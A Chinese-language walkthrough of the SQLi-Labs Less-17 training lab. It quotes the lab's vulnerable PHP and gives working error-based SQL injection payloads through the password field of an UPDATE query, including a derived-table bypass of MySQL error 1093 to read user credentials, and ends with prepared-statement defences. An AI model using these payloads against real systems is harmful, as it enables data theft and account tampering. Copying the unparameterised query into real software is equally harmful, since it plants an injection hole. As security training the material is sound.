# SQLi-Labs Less-17 POST UPDATE 报错注入 通关笔记

> 前 16 关都在 `SELECT` 里注入。
>
> **L17 换了语句：注入点在 `UPDATE` 里。**
>
> 而且它把用户名参数过滤了——**只能从密码参数下手。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-17 (POST - Update Query - Error Based - String) |
| 地址 | `http://localhost/sqli-labs/Less-17/` |
| 传参 | POST（`uname` / `passwd`） |
| 页面 | **重置密码**（不是登录） |
| 注入点 | **`passwd`** |
| 方法 | 报错注入 |

---

## 二、后台代码（关键）

```php
$uname = check_input($con1, $_POST['uname']);   // ← 被转义了！
$passwd = $_POST['passwd'];                     // ← 原样

// 先查用户是否存在
$sql = "SELECT username, password FROM users WHERE username= $uname LIMIT 0,1";
$row = mysqli_fetch_array($result);

if($row){
    $row1 = $row['username'];
    // 真正的注入点在这里
    $update = "UPDATE users SET password = '$passwd' WHERE username='$row1'";
    mysqli_query($con1, $update);

    if (mysqli_error($con1)) {
        print_r(mysqli_error($con1));      // ← 报错会打印
    }
}
```

### 2.1 两个参数命运不同

| 参数 | 处理 | 能注入吗 |
| --- | --- | --- |
| `uname` | `check_input()` 转义 | ❌ **不能** |
| `passwd` | 原样拼接 | ✅ **能** |

**所以这关只能从 `passwd` 下手。**

### 2.2 注入的语句

```sql
UPDATE users SET password = '$passwd' WHERE username='admin'
```

**你的 payload 落在 `'$passwd'` 这一对引号里。**

---

## 三、我的解题步骤

### 步骤 1：先找个存在的用户名

```
uname=admin
passwd=123
```

**必须用真实存在的用户名**，因为代码要先 `SELECT` 到用户，才会执行 `UPDATE`。

### 步骤 2：报错注入爆库名

```
uname=admin
passwd=1' and updatexml(1,concat(0x7e,database()),1) -- 
```

实测返回：

```
XPATH syntax error: '~security~'
```

### 步骤 3：爆表名

```
uname=admin
passwd=1' and updatexml(1,concat(0x7e,
(select group_concat(table_name) from information_schema.tables
where table_schema=database()),0x7e),1) -- 
```

实测：

```
XPATH syntax error: '~emails,referers,uagents,users~'
```

### 步骤 4：爆字段名

```
passwd=1' and updatexml(1,concat(0x7e,
(select group_concat(column_name) from information_schema.columns
where table_name='users' and table_schema=database()),0x7e),1) -- 
```

实测：

```
XPATH syntax error: '~id,username,password~'
```

### 步骤 5：读 users 表的数据（有个坑）

**直接查会报错：**

```
passwd=1' and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from users limit 0,1),0x7e),1) -- 
```

**报错内容里没有数据**，而且会提示：

```
You can't specify target table 'users' for update in FROM clause
```

**原因：MySQL 不允许"在 UPDATE users 的同时，子查询里再读 users"。**

### 步骤 6：用子查询绕过 1093

**把 `users` 包一层：**

```
passwd=1' and updatexml(1,concat(0x7e,
(select concat(username,0x3a,password) from (select * from users) t limit 0,1),0x7e),1) -- 
```

实测：

```
XPATH syntax error: '~Dumb:Dumb~'
```

**成功了。**

---

## 四、原理分析

### 4.1 为什么 `uname` 打不了

```php
function check_input($con, $value){
    // 会做 mysqli_real_escape_string 之类
    return $value;
}
```

**引号被转义成 `\'`，闭合不了。**

**这是 sqli-labs 故意设计的：告诉你"过滤了一个参数也没用"。**

### 4.2 为什么注入点在 UPDATE

```sql
UPDATE users SET password = '$passwd' WHERE username='admin'
                            └────┬────┘
                              注入点
```

**用 `and updatexml(...)` 让它在赋值表达式中报错。**

### 4.3 MySQL 错误 1093 是什么

```sql
UPDATE users SET ... WHERE ... (SELECT ... FROM users)
```

**MySQL 报：**

```
You can't specify target table 'users' for update in FROM clause
```

**意思：同一张表不能"边改边读"。**

**绕过方法：把子查询包成派生表**

```sql
... FROM (SELECT * FROM users) t ...
```

**这样 MySQL 会先物化出一个临时表 `t`，就不算"直接读目标表"了。**

### 4.4 这个技巧很常用

**在真实渗透里，遇到 UPDATE / DELETE 注入都要用它。**

```sql
-- 直接查（报 1093）
select ... from users

-- 包一层（可以）
select ... from (select * from users) t
```

---

## 五、和前面几关的区别

| | L13~L16 | **L17** |
| --- | --- | --- |
| 语句类型 | `SELECT` | **`UPDATE`** |
| 注入参数 | `uname` | **`passwd`** |
| 另一个参数 | 也能打 | **被转义，打不了** |
| 特殊坑 | 无 | **1093 错误** |
| 方法 | 报错/盲注 | **报错注入** |

### 5.1 新东西只有两个

1. **注入点在 UPDATE 语句里**
2. **遇到 1093 要用派生表绕过**

---

## 六、踩坑

### 坑 1：用 `uname` 注入

**被 `check_input` 转义了，打不通。**

**必须用 `passwd`。**

### 坑 2：用户名不存在

**代码逻辑是"先查用户，查到才 UPDATE"。**

**用户名必须真实存在（比如 `admin`）。**

### 坑 3：1093 错误

**读 `users` 表会被拦。**

**用 `(select * from users) t` 包一层。**

### 坑 4：报错只显示 32 字符

**`updatexml` 有限制，数据多要 `limit` 一条条取。**

### 坑 5：把 `admin` 的密码改掉了

**这关真的会执行 UPDATE！**

**如果你 payload 写的是 `passwd=1' -- `，admin 的密码就真的变成 `1` 了。**

**测试时可以改回来，或者换个不重要的账号。**

---

## 七、防御

### 7.1 预编译

```php
$stmt = $mysqli->prepare("UPDATE users SET password=? WHERE username=?");
$stmt->bind_param('ss', $newPass, $username);
$stmt->execute();
```

### 7.2 一个参数过滤不等于安全

**这关最想告诉你的是：**

> **只过滤 `uname`，忘了 `passwd`，照样被注入。**

**所有拼接进 SQL 的参数都必须处理，漏一个就等于没防。**

### 7.3 密码要哈希

```php
$hash = password_hash($newPass, PASSWORD_DEFAULT);
```

**就算被注入，拿到的也不是明文。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 注入点 | `passwd`（不是 `uname`） |
| 语句 | `UPDATE users SET password='$passwd'` |
| 方法 | 报错注入（`updatexml`） |
| 关键坑 | **错误 1093** |
| 绕过 | `(select * from users) t` |
| 结果 | 库名 `security`、表名、字段、数据 |

**一句话**：

> **L17 告诉你两件事：**
>
> **① 只过滤一个参数没用——另一个没过滤就是入口。**
> **② UPDATE 里读同一张表会报 1093，包一层派生表就能绕过。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [MySQL 错误 1093](https://dev.mysql.com/doc/refman/8.0/en/subquery-restrictions.html)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
